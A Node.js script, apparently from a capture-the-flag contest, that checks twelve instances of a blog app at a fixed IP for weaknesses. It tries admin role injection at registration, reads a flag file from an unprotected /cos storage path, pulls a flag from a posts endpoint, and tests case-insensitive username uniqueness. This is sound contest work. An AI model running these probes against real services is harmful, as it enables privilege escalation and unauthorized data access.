// probe70: 12 实例横评 —— 是否有实例默认给 admin / /cos 不设防 / 用户表大小写语义
import http from 'node:http';

const HOST = '110.42.47.164';
const PORTS = [32042, 32044, 32046, 32052, 32056, 32062, 32071, 32073, 32074, 32078, 32088, 32097];

const raw = (port, path, { method = 'GET', headers = {}, body = null, timeout = 8000 } = {}) =>
  new Promise((resolve) => {
    const req = http.request({ host: HOST, port, path, method, headers, timeout }, (res) => {
      let d = '';
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, text: d, h: res.headers }));
    });
    req.on('error', (e) => resolve({ status: 0, text: 'ERR:' + e.code, h: {} }));
    req.setTimeout(timeout, () => { req.destroy(); resolve({ status: 0, text: 'TIMEOUT', h: {} }); });
    if (body) req.write(body);
    req.end();
  });

const jpost = (port, p, obj, extra = {}) =>
  raw(port, p, { method: 'POST', headers: { 'content-type': 'application/json', ...extra }, body: JSON.stringify(obj) });

const rnd = () => Math.random().toString(36).slice(2, 8);

(async () => {
  for (const port of PORTS) {
    const idx = await raw(port, '/');
    const tag = idx.status === 200 && idx.text.length === 515 ? 'BLOG' : `OTHER(${idx.status}/${idx.text.length})`;
    if (tag !== 'BLOG') { console.log(`${port}  ${tag}  -- skip`); continue; }

    const u = 'p70' + rnd();
    const r = await jpost(port, '/api/register', { username: u, password: 'Passw0rd!', role: 'admin' });
    const sc = (r.h['set-cookie'] || []).join(';').match(/sid=([0-9a-f]+)/);
    const sid = sc ? sc[1] : null;
    const me = sid ? await raw(port, '/api/me', { headers: { cookie: `sid=${sid}` } }) : { status: 0, text: '-' };
    const cos = sid ? await raw(port, '/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: `sid=${sid}` } }) : { status: 0, text: '' };
    const p26 = sid ? await raw(port, '/api/posts?page_id=MjAyNg', { headers: { cookie: `sid=${sid}` } }) : { status: 0, text: '' };
    const prefix = (p26.text.match(/ISCTF\{[0-9a-f]+/) || ['-'])[0];

    // 大小写唯一性：注册 u 后试 UPPER(u)
    const r2 = await jpost(port, '/api/register', { username: u.toUpperCase(), password: 'Passw0rd!' });
    const r3 = await jpost(port, '/api/register', { username: u + 'x', password: 'Passw0rd!' });

    console.log(`${port} BLOG reg=${r.status} me=${me.status}${me.text.trim()} cos=${cos.status}/${cos.text.length} flag1=${prefix}`);
    console.log(`       case-insens? UPPER(${u})=${r2.status}  ctrl(${u}x)=${r3.status}  <-- 409 表示大小写不敏感`);
    if (cos.status === 200 && cos.text.includes('ISCTF')) console.log('\n%%%% FLAG %%%%\n' + cos.text);
    if (me.text.includes('admin')) console.log('  !!! role admin on ' + port);
  }
})();
